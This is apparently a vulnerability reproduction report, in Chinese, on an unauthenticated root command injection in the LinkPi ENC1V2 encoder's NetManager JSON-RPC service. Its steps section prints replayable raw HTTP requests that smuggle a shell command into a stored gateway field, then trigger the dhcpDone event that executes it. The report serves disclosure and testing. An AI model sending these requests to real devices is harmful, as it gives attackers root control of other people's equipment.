# VULN-netmanager-rpc-cmd-injection —— LinkPi ENC1V2 20260930 NetManager JSON-RPC 未认证命令注入（`/RPC2 net.update` + `net.onNewEvent dhcpDone` → `system()` 拼接，root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1V2（HiSilicon HI3520DV400，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`）
- 组件：`/link/bin/NetManager`（JSON-RPC，nginx `/RPC2` 反代 127.0.0.1:6002）
- 根因：
  - nginx 把 `/RPC2` 反代到 127.0.0.1:6002 且无鉴权；NetManager 的 `net.update` 接受任意字段并让其成为当前网络状态。
  - `net.onNewEvent` 的 `dhcpDone` 事件触发时，NetManager 用 `system()` 把状态字段拼进 shell 命令（如对 gw 执行命令），未转义。
- 触发：未认证 `POST /RPC2 net.update` 写入带 `; <cmd> ;` 的 gw → `POST /RPC2 net.onNewEvent`（dhcpDone）→ root 执行。
- 可观察现象（实测）：
  - `net.update` 返回 `{"result":true}`；`net.getState` 显示 gw=`nmk_7e7af3`。
  - `net.onNewEvent(dhcpDone)` 返回 `{"result":null}`；`GET /config/nm_746767fb.txt` 返回 `uid=0(root)`。
  - 容器内 `/proc/net/tcp` 显示非回环来源 192.168.65.1。
- 证据：`evidence/VULN-netmanager-rpc-cmd-injection.pcap`（398 帧，sha256 `af5b442c2329f678fc7d61bf79928a04fd37d3dbae9f194ad2ecacc7991def0b`）、`poc/VULN-netmanager-rpc-cmd-injection.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 前置条件：NetManager 必须运行（真机 `init.sh` 第 16 行无条件拉起；`app.sh` 的 `default_programs` 也含它）。
- 本实验容器内：镜像只起 php-fpm/nginx，用 docker exec 手工启动 `. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1`；之后 `/RPC2` 反代到 127.0.0.1:6002。
- 不需要会话、Digest、任何 header/凭据；不需要设备重启。
- 不覆盖：其他 RPC 后端（`/RPC`→6001、`/RPC3`→6003、`/RPC4`→6004、`/RPC5`→7010、`/RPC6`→7020、`/RPC7`→7030、`/RPC8`→7040、`/RPC9`→7050）；NetManager 其它方法（`net.getState`/`net.scanWifi`/`net.setSimpleWifi`/`net.update` 以外）未逐个审。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc1v2-20260930.zip`（83,712,509 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/HI3520D/rootfs/rootfs-enc1v2-20260930.zip`，
  Last-Modified 2026-10-10 07:38:28 GMT）
  - zip sha256：`c7f526e19e5e79cf2f6aaa89d0880142167c038af1cc20db609c8ba6eeb9bee3`
  - `rootfs.img`（UBI 镜像，101,842,944 字节，UBIFS 卷号 1277363997）sha256：`5dfff74026e447b14f2ad2fe21a65d1683413b1f10ee90a90ee37423bda15eed`
  - 解包：`ubireader_extract_files -o extracted/rootfs unz/rootfs.img`（ubi_reader 0.8.16，Python venv）；
    `tools/fix_perms.py` 按 UBIFS inode mode 还原权限位（dirs=304, files=1961, exec=829, links=1555；
    ubireader 在非 root 下提取为 0644）。
  - Web 文件核对：`/link/webflex` 与 ENC1 / ENC1V3 / MINI / AHD01 20260930 逐字节一致；
    `link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 与 ENC1 20260930 的关系：整棵 rootfs 逐字节比对，**只有 9 处差异**，全是机型配置/数据：
    `link/config/config.json`、`link/config/default/{config,group,hardware}.json`、`link/config/fac`、
    `link/config/gpio.json`、`link/config/group.json`、`link/config/hardware.json`，
    以及仅 ENC1V2 才有的 `link/config/misc/remote/{remote,remods,remfea}.json`；
    `/link/bin`、`/link/shell`（app.sh/gpio.sh/init.sh）、`/link/webflex`、`/usr/nginx`、`/usr/php`、`/bin`
    与 ENC1 逐字节一致，芯片同为 HI3520DV400。
- **镜像**：`linkpi-enc1v2:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:44b3da35ba36551abd368365f5a1f87cfd0c1159f97190ac72db9c8a146b5343`
  - `FROM scratch`，根为厂商 UBIFS rootfs 原样；ARM32 EABI5（uClibc，`/lib/ld-uClibc.so.0`）用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.20.2（uClibc），
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 机型配置：`group.json` `type`=ENC1V2；`hardware.json` `fac`=V2、`model`=ENC1V2、
     `function.button`=false、`function.remote`=true（ENC1 为 button=true / remote=false）；
     `config.json` 的 `output.ui`=false（ENC1 为 true）；`gpio.json` 多出若干 GPIO 条目；
     新增 `link/config/misc/remote/*.json`（遥控器按键映射）。`hardware.json` 的 `gpio` 段与 ENC1 相同
     （`type=himm`、`mux=himm 0x120F0104 0x0`）。
  2. 二进制/脚本/PHP 逐字节一致 → 20 条 VULN 根因原样存在；`service.json` 与 ENC1 相同
     （telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false）。
  3. 本轮 20 条 VULN 全部 PASS（无平台差异导致的 FAIL）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；用 docker exec 手工启动 NetManager。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1v2_20260930 linkpi-enc1v2:20260930
PORT=$(docker port linkpi_enc1v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec -d linkpi_enc1v2_20260930 sh -c '. /etc/profile; /qemu-arm-static /link/bin/NetManager > /tmp/netmgr.log 2>&1'
# 等 /RPC2 net.getState 返回 200 后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-netmanager-rpc-cmd-injection.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-netmanager-rpc-cmd-injection \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/nm_746767fb.txt` | 404 | 153 |
| 30 | `POST /RPC2` | 200 | 58 |
| 44 | `POST /RPC2` | 200 | 3424 |
| 58 | `POST /RPC2` | 200 | 3424 |
| 72 | `POST /RPC2` | 200 | 3424 |
| 87 | `POST /RPC2` | 200 | 3424 |
| 100 | `POST /RPC2` | 200 | 3424 |
| 114 | `POST /RPC2` | 200 | 3424 |
| 128 | `POST /RPC2` | 200 | 3424 |
| 142 | `POST /RPC2` | 200 | 3424 |
| 157 | `POST /RPC2` | 200 | 3424 |
| 170 | `POST /RPC2` | 200 | 3424 |
| 184 | `POST /RPC2` | 200 | 3424 |
| 198 | `POST /RPC2` | 200 | 3424 |
| 212 | `POST /RPC2` | 200 | 3424 |
| 226 | `POST /RPC2` | 200 | 3424 |
| 240 | `POST /RPC2` | 200 | 3424 |
| 255 | `POST /RPC2` | 200 | 3424 |
| 268 | `POST /RPC2` | 200 | 3424 |
| 282 | `POST /RPC2` | 200 | 3424 |
| 296 | `POST /RPC2` | 200 | 3424 |
| 310 | `POST /RPC2` | 200 | 3433 |
| 324 | `POST /RPC2` | 200 | 58 |
| 337 | `GET /config/nm_746767fb.txt` | 200 | 39 |
| 350 | `POST /RPC2` | 200 | 58 |
| 364 | `POST /RPC2` | 200 | 3433 |
| 378 | `POST /RPC2` | 200 | 58 |
| 391 | `GET /config/nm_src_40647cdb.txt` | 200 | 6900 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04ffb9061c35dc669523563a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=6626522b7a126538f8a22c7d4a667af1; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/nm_<hex>.txt` → 404

```http
GET /config/nm_746767fb.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04ffb9061c35dc669523563a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发 A：未认证 `POST /RPC2` `net.update`，state JSON 的 `interface.*.ip` 拼 `; id > /link/config/nm_<hex>.txt`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 179
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-04ffb9061c35dc669523563a
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.update", "params": ["{\"gw\": \"nmk_7e7af3\", \"interface\": {\"nmk_7e7af3\": {\"ip\": \"A; id > /link/config/nm_746767fb.txt; #\"}}}"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": true
}
```

### 第 4 步：触发 B：`POST /RPC2` `net.onNewEvent`（`["dhcpDone", "x"]`）→ NetManager 对事件参数 `system()`

```http
POST /RPC2 HTTP/1.1
Accept-Encoding: identity
Content-Length: 84
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-04ffb9061c35dc669523563a
Connection: close

{"id": 1, "jsonrpc": "2.0", "method": "net.onNewEvent", "params": ["dhcpDone", "x"]}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "id": 1,
    "jsonrpc": "2.0",
    "result": null
}
```

### 第 5 步：读回：`GET /config/nm_<hex>.txt` → `uid=0(root)`

```http
GET /config/nm_746767fb.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04ffb9061c35dc669523563a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 6 步：来源：`GET /config/nm_src_<hex>.txt`

```http
GET /config/nm_src_40647cdb.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-04ffb9061c35dc669523563a
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  11: 0100007F:CD2A 0100007F:1772 01 00000000:00000000 00:00000000 00000000     0        0 452986530 2 0000000046c81605 20 0 0 10 -1
  25: 160011AC:0050 0141A8C0:AE3E 01 00000000:00000000 00:00000000 00000000     0        0…
```

## 5. 判定依据（证据）

- `evidence/VULN-netmanager-rpc-cmd-injection.pcap`：**398 帧**；sha256 `af5b442c2329f678fc7d61bf79928a04fd37d3dbae9f194ad2ecacc7991def0b`
- nonce：`RV-04ffb9061c35dc669523563a`（MANIFEST 同名；PCAP 原始字节出现 **29** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57205`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/nm_746767fb.txt is 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /RPC2 net.update accepted unauthenticated: HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": true\n}\n'` |
| PASS | `trigger: net.getState() shows the attacker state as current gw: gw='nmk_7e7af3' (expected 'nmk_7e7af3')` |
| PASS | `trigger: POST /RPC2 net.onNewEvent(dhcpDone) accepted unauthenticated: HTTP 200 body[:120]='{\n    "id": 1,\n    "jsonrpc": "2.0",\n    "result": null\n}\n'` |
| PASS | `readback: GET /config/nm_746767fb.txt shows command output as root: HTTP 200 body='uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: request arrives from non-loopback client (container /proc/net/tcp): HTTP 200/200 established on :80 -> [('172.17.0.22', 80, '192.168.65.1', 44606)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- NetManager 其余 RPC 方法。
- 其他 RPC 后端。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-netmanager-rpc-cmd-injection.md`
